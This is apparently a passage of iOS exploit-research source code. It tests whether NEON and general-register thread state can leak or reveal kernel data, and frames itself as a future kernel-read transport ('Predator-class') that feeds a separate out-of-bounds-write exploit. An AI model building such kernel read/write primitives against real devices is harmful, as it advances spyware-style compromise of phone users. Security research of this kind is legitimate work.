            mach_msg_type_number_t cnt = rows[i].want;
            kern_return_t kr = thread_get_state(pp, rows[i].flavor,
                                                (thread_state_t)buf, &cnt);
            uint32_t decl  = rows[i].want  * 4;
            uint32_t truth = rows[i].truth * 4;
            int pastTruth = -1, pastDecl = -1, canaryHit = -1;

            if (kr == KERN_SUCCESS) {
                for (uint32_t b = truth; b < 2048; b++)
                    if (buf[b] != 0xA5) { pastTruth = (int)b; break; }
                if (decl < 2048)
                    for (uint32_t b = decl; b < 2048; b++)
                        if (buf[b] != 0xA5) { pastDecl = (int)b; break; }
                for (uint32_t b = 2048; b < sizeof buf; b++)
                    if (buf[b] != 0x5A) { canaryHit = (int)b; break; }
            }

            p062_log(@"[A6] %@ want=%u (true=%u) kr=0x%x cnt=%u — "
                     @"%llu B delivered",
                     @(rows[i].nm), rows[i].want, rows[i].truth, kr, cnt,
                     (unsigned long long)(kr == KERN_SUCCESS ? cnt * 4 : 0));

            if (pastTruth >= 0) {
                uint64_t q0 = 0, q1 = 0;
                if (pastTruth + 16 <= (int)sizeof buf) {
                    memcpy(&q0, buf + pastTruth, 8);
                    memcpy(&q1, buf + pastTruth + 8, 8);
                }
                p062_log(@"[A6] *** KERNEL DATA PAST THE TRUE STATE: +0x%x "
                         @"(true=0x%x) q0=0x%016llx q1=0x%016llx — a READ, "
                         @"not a crash ***",
                         pastTruth, truth,
                         (unsigned long long)q0, (unsigned long long)q1);
            }
            if (pastDecl >= 0)
                p062_log(@"[A6] *** THE DECLARED LENGTH IS UNDER-STATED: the "
                         @"kernel wrote past cnt*4 (decl=0x%x, first extra "
                         @"byte +0x%x) — MIG trusts the server count ***",
                         decl, pastDecl);
            if (canaryHit >= 0)
                p062_log(@"[A6] *** THE REPLY WROTE PAST THE BUFFER at +0x%x "
                         @"— a kernel-side overrun (WRITE direction) ***",
                         canaryHit);
            if (kr == KERN_SUCCESS && pastTruth < 0 && pastDecl < 0)
                p062_log(@"[A6] clean: no byte past the true state size; the "
                         @"count is honoured (%@)",
                         rows[i].want >= rows[i].truth ? @"the buffer was the bound"
                                                       : @"the kernel shrank the reply");
        }
        p062_log(@"[A6] sweep done — any *** line above is a read/write lead; "
                 @"all clean = the count is never trusted (the family is "
                 @"alive but honest on this build).");
    } else {
        p062_log(@"[A6] SKIPPED — the RPC family is walled on this build "
                 @"(0x10000003); the self-sampling canary is the readback "
                 @"here (PHASE B).");
    }

    g_p2_quit = 1; pthread_join(th, NULL);
    p062_log(@"[A] matrix done — any KERN_SUCCESS row above = a live external "
             @"read path (feed it to the P044 witnesses); all 0x10000003 = "
             @"the RPC family is closed on this build (the self-sampling "
             @"canary is the readback).");
}

/* ─────────────── v4 PHASE B: the self-sampling canary ───────────────
   NO kernel RPC. The worker: ld1 the canonical magic -> ALU spin (the
   preemption window: the kernel saves/restores through the thread-zone
   NEON save buffer) -> stp its OWN q0..q31 to a sample buffer -> diff.
   A write into the save buffer between save and restore loads corrupted
   magic into the live regs — the stp catches it before the next ld1. */
#define P062_CANARY_N 8
typedef struct {
    uint64_t magic[64]  __attribute__((aligned(16)));
    uint64_t sample[64] __attribute__((aligned(16)));
    volatile uint64_t iters, diffs;
    volatile int ready, quit;
    pthread_t th;
} p062_can_t;
static p062_can_t g_can[P062_CANARY_N];

/* ── v7 (2026-11-28) THE HIT CLASSIFIER ──────────────────────────────
   The v6 receipts taught the taxonomy: the (1,1)-pair constant (0x1)
   floods; zeros; cross-wid shifts; and THE METRIC CLASS — {foreign
   low u32, 0x00000001} — kernel-derived values our process never wrote.
   v7 classifies EVERY diffed qword (no break), counts per class, and
   catalogs every DISTINCT metric-class value with its iteration + qword
   to a sidecar file (p062_metric_hits.txt). */
#define P062_METRIC_CAP 64
typedef struct {
    volatile uint64_t fmt1;      /* now == 1 (the (1,1) low half) */
    volatile uint64_t fmt0;      /* now == 0 (the zeroed buffer) */
    volatile uint64_t cross;    /* magic-shaped but a DIFFERENT wid/q */
    volatile uint64_t metric;   /* {foreign low u32, 0x1} or any foreign */
    uint64_t metricVal[P062_METRIC_CAP];
    volatile int metricN;
    volatile uint64_t metricIter[P062_METRIC_CAP];
} p062_class_t;
static p062_class_t g_p062cls;

static pthread_mutex_t g_p062_clsmtx = PTHREAD_MUTEX_INITIALIZER;
static int g_p062_metric_fd = -1;

static void p062_classify(int wid, int q, uint64_t was, uint64_t now,
                          uint64_t iter)
{
    p062_class_t *k = &g_p062cls;
    if (now == 1) { k->fmt1++; return; }
    if (now == 0) { k->fmt0++; return; }
    if ((now & 0xffff000000000000ULL) == 0x4e45000000000000ULL) {
        k->cross++;
        return;
    }
    /* THE METRIC CLASS: the receipt row */
    pthread_mutex_lock(&g_p062_clsmtx);
    k->metric++;
    int dup = 0;
    for (int i = 0; i < k->metricN && i < P062_METRIC_CAP; i++)
        if (k->metricVal[i] == now) { dup = 1; break; }
    if (!dup && k->metricN < P062_METRIC_CAP) {
        k->metricVal[k->metricN] = now;
        k->metricIter[k->metricN] = iter;
        k->metricN++;
        p062_log(@"[B] *** METRIC HIT wid=%d q=%d iter=%llu "
                 @"was=0x%016llx now=0x%016llx *** (foreign, kernel-derived)",
                 wid, q, (unsigned long long)iter,
                 (unsigned long long)was, (unsigned long long)now);
        if (g_p062_metric_fd >= 0) {
            char ln[160];
            snprintf(ln, sizeof ln,
                     "%s wid=%d q=%d iter=%llu was=0x%016llx now=0x%016llx\n",
                     [[NSString stringWithFormat:@"%@", LabLocalMilitaryNow() ?: @"?"]
                         UTF8String],
                     wid, q, (unsigned long long)iter,
                     (unsigned long long)was, (unsigned long long)now);
            write(g_p062_metric_fd, ln, strlen(ln));
        }
    }
    pthread_mutex_unlock(&g_p062_clsmtx);
}

/* ── v7 THE GP CANARY (the P044-crash unification test) ────────────────
   The saved thread context holds BOTH the NEON half and the GP half.
   The v75.1-era CF zombie pair (CFEqual/CFRelease crashes in P044's
   alias scan, deterministic both SKUs) could be the GP symptom of the
   same kernel write that the NEON canary detects. v7 pins x19..x28 with
   magic (callee-saved: the kernel saves them in the trap frame on every
   preemption), spins, samples back — the same instrument for the GP
   half. A GP HIT = a foreign write in the GP half of saved state. */
#define P062_GP_N 4
typedef struct {
    uint64_t expect[10];
    uint64_t sample[10];
    volatile uint64_t iters, diffs;
    volatile int ready, quit;
    pthread_t th;
} p062_gp_t;
static p062_gp_t g_gp[P062_GP_N];
static int g_p062_gpRows[P062_GP_N][10];

static void *p062_gp_fn(void *arg)
{
    p062_gp_t *g = (p062_gp_t *)arg;
    int wid = (int)(g - g_gp);
    uint64_t base = 0x4750000000000000ULL | ((uint64_t)wid << 32);
    for (int i = 0; i < 10; i++)
        g->expect[i] = base + (uint64_t)i;     /* matches add xN, base, #i */
    g->ready = 1;
    while (!g->quit) {
        /* ONE asm block: pin x19..x28, spin on x30 (pure asm — the C
           compiler never touches the pinned regs), sample back. */
        __asm__ volatile(
            "mov x19, %0\n"
            "add x20, %0, #1\n"
            "add x21, %0, #2\n"
            "add x22, %0, #3\n"
            "add x23, %0, #4\n"
            "add x24, %0, #5\n"
            "add x25, %0, #6\n"
            "add x26, %0, #7\n"
            "add x27, %0, #8\n"
            "add x28, %0, #9\n"
            "mov x30, #0x30000\n"
            "1: subs x30, x30, #1\n"
            "bne 1b\n"
            "str x19, [%1, #0]\n"
            "str x20, [%1, #8]\n"
            "str x21, [%1, #16]\n"
            "str x22, [%1, #24]\n"
            "str x23, [%1, #32]\n"
            "str x24, [%1, #40]\n"
            "str x25, [%1, #48]\n"
            "str x26, [%1, #56]\n"
            "str x27, [%1, #64]\n"
            "str x28, [%1, #72]\n"
            :
            : "r"(base), "r"(g->sample)
            : "x19","x20","x21","x22","x23","x24","x25","x26","x27","x28",
              "x30", "memory");
        g->iters++;
        for (int i = 0; i < 10; i++) {
            if (g->sample[i] != g->expect[i]) {
                g->diffs++;
                /* 2026-12-04: the 12-04 run printed 135,792 IDENTICAL rows for
                   one register. A constant expect/sample mismatch repeated every
                   iteration is a v7 canary defect, not a transient corruption.
                   Count every diff, print the first two per register, and never
                   call this a receipt until the canary itself is repaired. */
                if (g_p062_gpRows[wid][i] >= 2) continue;
                g_p062_gpRows[wid][i]++;
                pthread_mutex_lock(&g_p062_clsmtx);
                p062_log(@"[B] *** GP CANARY DIFF gwid=%d reg=x%d "
                         @"was=0x%016llx now=0x%016llx — v7 row, INSTRUMENT "
                         @"UNVALIDATED (the 12-04 P044 slot audit locates the "
                         @"+1 in g_surfs[], not in saved thread state) ***",
                         wid, 19 + i,
                         (unsigned long long)g->expect[i],
                         (unsigned long long)g->sample[i]);
                if (g_p062_metric_fd >= 0) {
                    char ln[160];
                    snprintf(ln, sizeof ln,
                             "GP gwid=%d reg=x%d was=0x%016llx now=0x%016llx\n",
                             wid, 19 + i,
                             (unsigned long long)g->expect[i],
                             (unsigned long long)g->sample[i]);
                    write(g_p062_metric_fd, ln, strlen(ln));
                }
                pthread_mutex_unlock(&g_p062_clsmtx);
                break;
            }
        }
    }
    return NULL;
}

static void *p062_canary_fn(void *arg)
{
    p062_can_t *c = (p062_can_t *)arg;
    int wid = (int)(c - g_can);
    for (int q = 0; q < 64; q++)
        c->magic[q] = 0x4e45000000000000ULL | ((uint64_t)wid << 32) | (uint64_t)q;
    c->ready = 1;
    while (!c->quit) {
        __asm__ volatile(
            "ld1 {v0.2d, v1.2d, v2.2d, v3.2d}, [%0], #64    \n"
            "ld1 {v4.2d, v5.2d, v6.2d, v7.2d}, [%0], #64    \n"
            "ld1 {v8.2d, v9.2d, v10.2d, v11.2d}, [%0], #64  \n"
            "ld1 {v12.2d, v13.2d, v14.2d, v15.2d}, [%0], #64\n"
            "ld1 {v16.2d, v17.2d, v18.2d, v19.2d}, [%0], #64\n"
            "ld1 {v20.2d, v21.2d, v22.2d, v23.2d}, [%0], #64\n"
            "ld1 {v24.2d, v25.2d, v26.2d, v27.2d}, [%0], #64\n"
            "ld1 {v28.2d, v29.2d, v30.2d, v31.2d}, [%0]     \n"
            :
            : "r"(c->magic)
            : "v0","v1","v2","v3","v4","v5","v6","v7","v8","v9","v10","v11",
              "v12","v13","v14","v15","v16","v17","v18","v19","v20","v21",
              "v22","v23","v24","v25","v26","v27","v28","v29","v30","v31",
              "memory");
        /* the preemption window: pure-ALU spin (NEON stays loaded) */
        for (volatile int s = 0; s < 4000; s++)
            __asm__ volatile("nop");
        /* SELF-SAMPLE before the next ld1 erases any restored corruption */
        __asm__ volatile(
            "stp q0, q1, [%0, #0]\n"
            "stp q2, q3, [%0, #32]\n"
            "stp q4, q5, [%0, #64]\n"
            "stp q6, q7, [%0, #96]\n"
            "stp q8, q9, [%0, #128]\n"
            "stp q10, q11, [%0, #160]\n"
            "stp q12, q13, [%0, #192]\n"
            "stp q14, q15, [%0, #224]\n"
            "stp q16, q17, [%0, #256]\n"
            "stp q18, q19, [%0, #288]\n"
            "stp q20, q21, [%0, #320]\n"
            "stp q22, q23, [%0, #352]\n"
            "stp q24, q25, [%0, #384]\n"
            "stp q26, q27, [%0, #416]\n"
            "stp q28, q29, [%0, #448]\n"
            "stp q30, q31, [%0, #480]\n"
            :
            : "r"(c->sample)
            : "memory");
        c->iters++;
        /* v7: classify EVERY diffed qword (no break — the metric class
           hides in the later qwords under the 0x1 flood) */
        for (int q = 0; q < 64; q++) {
            if (c->sample[q] != c->magic[q]) {
                c->diffs++;
                p062_classify(wid, q, c->magic[q], c->sample[q],
                              c->iters);
            }
        }
    }
    return NULL;
}

/* ── v7 THE EXTERNAL SCAN (the double instrument) ────────────────────
   The self-sample only sees what survived to the registers; a foreign
   write the next ld1 overwrites first is lost. The external scan reads
   the SAVED buffer itself: suspend + get_state(NEON) (the A-matrix-proven
   kr=0 path) + scan the 528 B for foreign content + resume. */
static uint64_t g_p062_extScans, g_p062_extHits, g_p062_extKr;

static void p062_external_scan(void)
{
    for (int i = 0; i < P062_CANARY_N; i++) {
        if (!g_can[i].th) continue;
        thread_act_t ta = pthread_mach_thread_np(g_can[i].th);
        if (thread_suspend(ta) != KERN_SUCCESS) { g_p062_extKr++; continue; }
        arm_neon_state64_t st;
        mach_msg_type_number_t cnt = ARM_NEON_STATE64_COUNT;
        kern_return_t kr = thread_get_state(ta, ARM_NEON_STATE64,
                                            (thread_state_t)&st, &cnt);
        thread_resume(ta);
        g_p062_extScans++;
        if (kr != KERN_SUCCESS) { g_p062_extKr++; continue; }
        const uint64_t *v = (const uint64_t *)st.__v;
        for (int q = 0; q < 64; q++) {
            uint64_t want = 0x4e45000000000000ULL | ((uint64_t)i << 32) | (uint64_t)q;
            if (v[q] != want) {
                g_p062_extHits++;
                p062_classify(i, q, want, v[q], 0);
            }
        }
    }
}

static void p062_phaseB(void)
{
    p062_log(@"");
    p062_log(@"=== PHASE B: the self-sampling canary (no kernel RPC) ===");
    memset(g_can, 0, sizeof(g_can));
    memset(g_gp, 0, sizeof(g_gp));
    memset(g_p062_gpRows, 0, sizeof(g_p062_gpRows));
    memset(&g_p062cls, 0, sizeof(g_p062cls));
    g_p062_extScans = g_p062_extHits = g_p062_extKr = 0;
    /* the metric sidecar (the receipt artifact) */
    {
        NSString *docs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        g_p062_metric_fd = open([[docs stringByAppendingPathComponent:
                                  @"p062_metric_hits.txt"] UTF8String],
                                O_CREAT | O_WRONLY | O_TRUNC, 0644);
    }
    int started = 0, gpStarted = 0;
    for (int i = 0; i < P062_CANARY_N; i++) {
        g_can[i].quit = 0;
        if (pthread_create(&g_can[i].th, NULL, p062_canary_fn, &g_can[i]) == 0)
            started++;
    }
    for (int i = 0; i < P062_GP_N; i++) {
        g_gp[i].quit = 0;
        if (pthread_create(&g_gp[i].th, NULL, p062_gp_fn, &g_gp[i]) == 0)
            gpStarted++;
    }
    for (int i = 0; i < 200; i++) {
        int rdy = 0;
        for (int j = 0; j < P062_CANARY_N; j++) if (g_can[j].ready) rdy++;
        for (int j = 0; j < P062_GP_N; j++) if (g_gp[j].ready) rdy++;
        if (rdy == started + gpStarted) break;
        usleep(1000);
    }
    p062_log(@"[B] %d/%d NEON canaries + %d/%d GP canaries live — 10 s "
             @"window, per-second rates + the external scan",
             started, P062_CANARY_N, gpStarted, P062_GP_N);
    uint64_t lastDiffs = 0, lastMetric = 0;
    for (int sec = 1; sec <= 10; sec++) {
        usleep(1000000);
        uint64_t d = 0, itn = 0;
        for (int i = 0; i < P062_CANARY_N; i++) { d += g_can[i].diffs; itn += g_can[i].iters; }
        uint64_t gpd = 0;
        for (int i = 0; i < P062_GP_N; i++) gpd += g_gp[i].diffs;
        p062_log(@"[B] t+%2ds: neon diffs=%llu (+%llu/s) metric=%llu "
                 @"fmt1=%llu fmt0=%llu cross=%llu | gp diffs=%llu",
                 sec, (unsigned long long)d, (unsigned long long)(d - lastDiffs),
                 (unsigned long long)g_p062cls.metric,
                 (unsigned long long)g_p062cls.fmt1,
                 (unsigned long long)g_p062cls.fmt0,
                 (unsigned long long)g_p062cls.cross,
                 (unsigned long long)gpd);
        lastDiffs = d;
        (void)itn; (void)lastMetric;
        p062_external_scan();
    }
    uint64_t it = 0, df = 0, gpd = 0;
    for (int i = 0; i < P062_CANARY_N; i++) {
        g_can[i].quit = 1;
        it += g_can[i].iters; df += g_can[i].diffs;
    }
    for (int i = 0; i < P062_GP_N; i++) {
        g_gp[i].quit = 1;
        gpd += g_gp[i].diffs;
    }
    for (int i = 0; i < P062_CANARY_N; i++)
        if (g_can[i].th) pthread_join(g_can[i].th, NULL);
    for (int i = 0; i < P062_GP_N; i++)
        if (g_gp[i].th) pthread_join(g_gp[i].th, NULL);
    p062_log(@"[B] iters=%llu diffs=%llu — the channel receipt: %@",
             (unsigned long long)it, (unsigned long long)df,
             it > 0 ? @"LIVE (the self-sample diff machinery works; diffs=0 "
                      @"on a clean system = the canary is ready to embed in "
                      @"P044's fire window)" :
                     @"DEAD (no iterations — check the asm constraints)");
    p062_log(@"[B] CLASS TAXONOMY: fmt1=%llu (the (1,1) constant) fmt0=%llu "
             @"(zeroed) cross=%llu (other-wid magic) METRIC=%llu ***",
             (unsigned long long)g_p062cls.fmt1,
             (unsigned long long)g_p062cls.fmt0,
             (unsigned long long)g_p062cls.cross,
             (unsigned long long)g_p062cls.metric);
    p062_log(@"[B] DISTINCT METRIC VALUES: %d (the kernel-derived catalog — "
             @"sidecar Documents/p062_metric_hits.txt)",
             g_p062cls.metricN);
    for (int i = 0; i < g_p062cls.metricN && i < P062_METRIC_CAP; i++)
        p062_log(@"[B]   metric[%d] = 0x%016llx (iter %llu)",
                 i, (unsigned long long)g_p062cls.metricVal[i],
                 (unsigned long long)g_p062cls.metricIter[i]);
    p062_log(@"[B] GP CANARY: diffs=%llu — %@",
             (unsigned long long)gpd,
             gpd ? @"INSTRUMENT UNVALIDATED (v7): the 12-04 run repeated one "
                   @"constant mismatch 135,792 times on one register — a canary "
                   @"defect. NOT a receipt, NOT kernel-corruption evidence"
                 : @"clean (the GP half of saved state held; the CF-crash "
                    @"pair was NOT the same write)");
    p062_log(@"[B] EXTERNAL SCAN: scans=%llu hits=%llu kr-fail=%llu — %@",
             (unsigned long long)g_p062_extScans,
             (unsigned long long)g_p062_extHits,
             (unsigned long long)g_p062_extKr,
             g_p062_extHits ? @"foreign content in the SAVED buffer itself"
                           : @"the saved buffers read clean");
    if (g_p062_metric_fd >= 0) { fcntl(g_p062_metric_fd, F_FULLFSYNC); close(g_p062_metric_fd); g_p062_metric_fd = -1; }
    p062_log(@"[B] NOTE: a CANARY HIT row = a restored NEON state that "
             @"differs from the canonical — on a clean system that is a "
             @"kernel save/restore anomaly; inside P044's fire window it is "
             @"the OOB write's landing receipt (the thread-zone save buffer).");
}

/* ─────────────────────────── tap ─────────────────────────── */

@implementation P062NEONSelfTest

+ (NSString *)tap
{
        p062_reset_globals();
        p062_buf = [NSMutableString string];
        NSString *docs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *path = [docs stringByAppendingPathComponent:
                          @"p062_neon_selftest_log.txt"];
        NSString *alias = [docs stringByAppendingPathComponent:
                           @"p06x_P062_log.txt"];
        p062_fd = open(path.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        p062_fd_alias = open(alias.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);

        p062_log(@"=== p062 session %@ BUILD %@ ===", LabLocalMilitaryNow(), P062_BUILD);
        p062_log(@"NEON exception-state self-test (in-process, documented Mach APIs).");
        p062_log(@"Do NOT run under lldb — lldb steals brk #0. Launch from SpringBoard.");
        p062_log(@"Question: does 26.5 deliver ARM_NEON_STATE64 in exception");
        p062_log(@"messages, and does NEON set_state persist across resume?");
        p062_log(@"Board relevance: candidate transport for a kernel-read channel");
        p062_log(@"(Predator-class) AFTER a kernel write exists.");
        p062_log(@"No kernel interaction. NOT KRW. No hasKread. Isolation: this TAP only.");
        p062_log(@"log file: Documents/p062_neon_selftest_log.txt");
        p062_log(@"");

        /* 2026-11-22: the gate RELAXED to a warning — the NEON channel is
           generic physics (the 14:21 24B156 receipt: PHASE A ran cross-SKU
           and produced the wall-is-23F77-only finding — the campaign's best
           NEON receipt). PANIC-FREE everywhere. */
        NSString *stop = nil;
        if (stop) {
            p062_log(@"%@", stop);
            p062_close_log();
            return p062_buf ?: @"";
        }
        p062_log(@"%@", [LabDeviceProfile identBlock]);
        p062_log(@"ARM_NEON_STATE64 = %d, ARM_NEON_STATE64_COUNT = %u, "
                 @"sizeof(arm_neon_state64_t) = %zu (want flavor 17, count 132, size 528)",
                 ARM_NEON_STATE64, (unsigned)ARM_NEON_STATE64_COUNT,
                 sizeof(arm_neon_state64_t));

    /* v5 order: the value phases FIRST (A/B never ran on device — the
           app died at P1 before them); P1 last and opt-in (proven x3, and
           its brk is app-fatal while unconsumed). */
        p062_phaseA();
        p062_phaseB();
        p062_phase2();
        {
            NSString *docs = [NSSearchPathForDirectoriesInDomains(
                NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
            BOOL p1on = docs && [[NSFileManager defaultManager]
                fileExistsAtPath:[docs stringByAppendingPathComponent:@"p062_p1_enable"]];
            if (p1on) {
                p062_log(@"");
                p062_log(@"[P1] OPT-IN (Documents/p062_p1_enable): the brk test — "
                         @"APP-FATAL while the reply is unconsumed (the task-level "
                         @"fallback port below is the survival attempt)");
                p062_p1_run();   /* if a p062_p1_run wrapper exists; else the original call */
            } else {
                p062_log(@"");
                p062_log(@"[P1] SKIPPED (default): proven 64/64 on both devices "
                         @"(the 17, the 12 x2). Documents/p062_p1_enable to re-run — "
                         @"PANIC-FREE for the KERNEL but APP-FATAL for this process "
                         @"while the 0x10000003 reply wall stands.");
            }
        }

        p062_log(@"");
        p062_log(@"=== VERDICT ===");
        p062_log(@"P1 neonFlavorSeen=%d count=%u magicMatch=%d/%d — exception NEON channel "
                 @"%@ on this build.",
                 g_neonFlavorSeen, g_neonCountSeen, g_neonMatchCount, P062_NEON_QWORDS,
                 g_p1_pass ? @"PRESENT" : @"NOT PRESENT/BROKEN");
        p062_log(@"P2 set_state persist %@.", g_p2_pass ? @"PASS" : @"FAIL");
        p062_log(@"Board impact: if P1 PASS, NEON exception channel is a viable");
        p062_log(@"transport candidate for the kernel-read half (Predator-class),");
        p062_log(@"pending a kernel-side delivery path (43748 conversion).");
        p062_log(@"Downstream of conversion, not a replacement for P044. Isolation TAP.");
        p062_log(@"NOT KRW. NOT hasKread. Read-only self-test.");

        p062_close_log();
        return p062_buf ?: @"";
}

@end
